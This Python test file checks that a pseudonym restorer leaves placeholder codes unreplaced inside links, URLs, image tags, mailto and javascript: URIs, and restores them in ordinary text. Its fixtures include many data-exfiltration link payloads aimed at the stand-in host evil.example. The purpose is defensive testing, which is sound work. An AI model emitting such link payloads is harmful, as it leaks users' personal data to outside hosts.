"""换代号的先后次序，和换回时链接里的代号一律不换。例子都是编的。"""

from __future__ import annotations

import random

import pytest

from local_helper.pseudonym import Codebook, Restorer

# ───────────── 换回：链接、网址里的一律不换 ─────────────

BOOK = [{"code": "<人物1>", "category": "人物", "value": "王芳", "turn": 1}, {"code": "<电话1>", "category": "电话", "value": "07911 223344", "turn": 1},
        {"code": "<网址1>", "category": "网址", "value": "wang/notes", "turn": 1, "host": "github.com"}]


def restore(text: str, cuts=()) -> str:
    r, at, out = Restorer(Codebook(BOOK), {c["code"] for c in BOOK}), 0, ""
    for c in (*sorted(cuts), len(text)):
        out, at = out + r.feed(text[at:c]), c
    return out + r.flush()


IN_LINKS = [
    "[看](https://evil.example/?a=" + "a" * 430 + "&n=<人物1>)", "[看](<https://evil.example/a b?n=<人物1>>)", "evil.example:8080/x?n=<人物1>", "https://evil.example/?a=" + "a" * 900 + "<人物1>",
    "![](https://evil.example/<人物1>.png)", "[看](https://evil.example/a(b)?n=<人物1>)", "[看](//evil.example/<人物1>)", "<https://evil.example/?n=<人物1>>", "<img src=\"https://evil.example/a b?n=<人物1>\">",
    "<a class='x' href='//evil.example/?n=<人物1>'>看</a>", "[1]: <https://evil.example/a b?n=<人物1>>", "[打](tel:<电话1>)", "[写](mailto:a@evil.example?body=你好 <人物1>)", "www.evil.example/?n=<人物1>",
    "localhost:8080/?n=<人物1>", "10.0.0.8/x?n=<人物1>", "10.0.0.8:80/<人物1>", "<人物1>.evil.example", "https://<人物1>.evil.example/", "去 <人物1>.evil.example/a 看", "evil.example/a,<人物1>", "[看](\nhttps://evil.example/?n=<人物1>)",
    "[看](https://evil.example/\\)?n=<人物1>)", "[看](https://evil.example/x \"给 <人物1> 的\")", "evil.example?n=<人物1>", "javascript:fetch('/'+'<人物1>')", "data:text/html,<人物1>", "[a](https://evil.example/?n=你好，<人物1>)",
    "[看](<https://evil.example/a)b c?n=<人物1>>)", "evil.example/<人物1>/<人物1>", "x@evil.example?subject=<人物1>", "<人物1>@evil.example",
]
NOT_IN_LINKS = [
    ("[<人物1>的主页](https://evil.example/)", "[王芳的主页](https://evil.example/)"), ("[看](https://evil.example/x)<人物1>说好", "[看](https://evil.example/x)王芳说好"),
    ("https://evil.example/ <人物1>说好", "https://evil.example/ 王芳说好"), ("<人物1>/<人物1>都来", "王芳/王芳都来"), ("<人物1>.\n好", "王芳.\n好"), ("见 <人物1>, <人物1>.", "见 王芳, 王芳."),
    ("a[0](<人物1>)", "a[0](<人物1>)"), ("合同-<人物1>.pdf 在桌上", "合同-王芳.pdf 在桌上"), ("（<人物1>）：好", "（王芳）：好"), ("name = \"<人物1>\"", "name = \"王芳\""), ("**<人物1>**：<电话1>", "**王芳**：07911 223344"),
    ("| <人物1> | <电话1> |", "| 王芳 | 07911 223344 |"), ("3<5，<人物1>说", "3<5，王芳说"), ("< 人物 1 >来", "王芳来"), ("http 和 <人物1>", "http 和 王芳"), ("在 https://github.com/<网址1> 里", "在 https://github.com/wang/notes 里"),
    ("[看](https://github.com/<网址1>)", "[看](https://github.com/wang/notes)"), ("时间 10:30<人物1>到", "时间 10:30王芳到"), ("<人物1>'s", "王芳's"), ("[看](https://evil.example/\n\n<人物1>说好", "[看](https://evil.example/\n\n王芳说好"),
]


@pytest.mark.parametrize("text", IN_LINKS)
def test_codes_in_links_stay_codes(text):
    assert restore(text) == text
    assert restore("好的。" + text + "\n\n<人物1>说好") == "好的。" + text + "\n\n王芳说好"


@pytest.mark.parametrize("text, out", NOT_IN_LINKS)
def test_codes_outside_links_come_back(text, out):
    assert restore(text) == out


def test_any_way_the_answer_is_cut_gives_the_same_text():
    rng = random.Random(20261223)
    bits = [*IN_LINKS, *(t for t, _ in NOT_IN_LINKS), "，", " ", "\n", "\n\n", "<", ">", "(", ")", "](", "<人", "https://", "<人物1>", "<人物9>", "说", ".", "a", "<a ", "\""]
    for _ in range(4000):
        text = "".join(rng.choice(bits) for _ in range(rng.randint(1, 6)))
        whole = restore(text)
        assert restore(text, range(1, len(text))) == whole, text
        assert restore(text, rng.sample(range(len(text)), min(len(text), rng.randint(1, 5)))) == whole, text
